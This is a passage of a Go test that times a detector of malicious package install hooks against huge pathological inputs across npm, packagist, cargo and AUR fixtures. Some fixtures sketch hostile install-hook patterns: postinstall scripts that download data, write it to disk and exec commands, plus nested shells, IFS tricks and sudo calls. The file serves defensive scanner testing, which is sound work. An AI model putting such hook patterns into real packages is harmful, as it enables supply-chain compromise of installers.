		"hook file names":      {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: " + repeat("a?*b ", 30000), PkgbuildContent: repeat("// ==== a.js ====\n1<<a\n", 20000)},
		"hook scripts":         {Name: "p", Ecosystem: "npm", PkgbuildContent: "// ==== package/package.json ====\n{\"scripts\":{\"install\":\"a0\"" + numbered(15000, `,"a%d":"a1 a2 a3"`) + "}}\n// ==== package/a.js ====\n1<<a\n"},
		"many manifests":       {Name: "p", Ecosystem: "npm", PkgbuildContent: repeat("// ==== package.json ====\n{\"scripts\":{\"install\":\"a\"}}\n1<<a\n", 9000)},
		"composer comments":    {Name: "p", Ecosystem: "packagist", InstallScriptContent: `{"scripts":{"a":["php -r $a` + repeat("/*#//", 60000) + `"]}}`},
		"rust name chain":      hookFixture("cargo", rust+numbered(9000, "let v%d=v1;")),
		"Buffer.from":          npmPkg("postinstall: node r.js\n", "r.js", "b=await r.arrayBuffer();"+repeat("fs.writeFile(f,Buffer.from(b));", 13000)),
		"open write calls":     npmPkg("postinstall: node r.js\n", "r.js", "b=await r.arrayBuffer();"+repeat("writeFile((f,", 13000)+repeat("fs.writeFile(f,Buffer.from(b));", 9000)),
		"many loads":           npmPkg("postinstall: node r.js\n", "r.js", "b=await r.arrayBuffer();fs.writeFile(f,Buffer.from(b));"+numbered(20000, "require('./r.js');/*%d*/")),
		"many commands":        npmPkg("postinstall: node r.js\n", "r.js", "'child_process';b=await r.arrayBuffer();fs.writeFile(f,Buffer.from(b));"+repeat("exec('tar x',['a']);", 20000)),
		"IFS uses, one shell":  {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: " + repeat("s=$IFS;IFS=$s;", 20000)},
		"IFS many files":       {Name: "p", Ecosystem: "npm", PkgbuildContent: repeat("// ==== a.js ====\ns=$IFS;sh a.js;IFS=$s\n", 9000)},
		"sudo flags":           {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: " + repeat("sudo -u a ", 20000)},
		"cmd switches":         {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: cmd " + repeat("/d", 60000)},
		"nested shells":        {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: " + repeat("npm_config_global=true sh -ce ", 9000)},
		"rust matches":         hookFixture("cargo", rust+repeat("match a{", 20000)),
		"rust match arms":      hookFixture("cargo", rust+"fn a(){match a{"+repeat("Some(p)=>p,", 20000)+"}}"),
		"rust method chain":    hookFixture("cargo", rust+"fn a(){a"+repeat(".map(|p|p)", 15000)+"}"),
		"rust open closures":   hookFixture("cargo", rust+repeat("a.map(|p|", 20000)),
		"rust for patterns":    hookFixture("cargo", rust+repeat("for (a,b) in [(C,", 12000)),
		"rust let patterns":    hookFixture("cargo", rust+repeat("let (a,b)=(C,", 12000)),
		"rust macros":          hookFixture("cargo", rust+repeat("macro_rules! a{($p:expr)=>{a!(C)}}", 6000)),
		"rust open macros":     hookFixture("cargo", rust+repeat("macro_rules! a{(", 15000)),
		"shifts on one line":   hookFixture("aur", repeat("$((1<<a)) ", 20000)),
		"open arithmetic":      hookFixture("aur", repeat("((", 90000)+"1<<a"),
		"open substitutions":   {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: " + repeat("$(", 90000)},
		"nested substitution":  {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: " + repeat("$(", 40000) + repeat(")", 40000)},
		"repeated -c":          {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: sh " + repeat("-c ", 30000)},
		"composer calls":       {Name: "p", Ecosystem: "packagist", InstallScriptContent: `{"scripts":{"a":["` + repeat("php -r exec('vendor/bin/a');", 6000) + `"]}}`},
	} {
		at := cpuTime()
		Detect(ctx)
		took := cpuTime() - at
		if took > limit {
			t.Errorf("%s: %s", name, took)
		}
		t.Logf("%-20s %s", name, took.Round(time.Millisecond))
	}
}
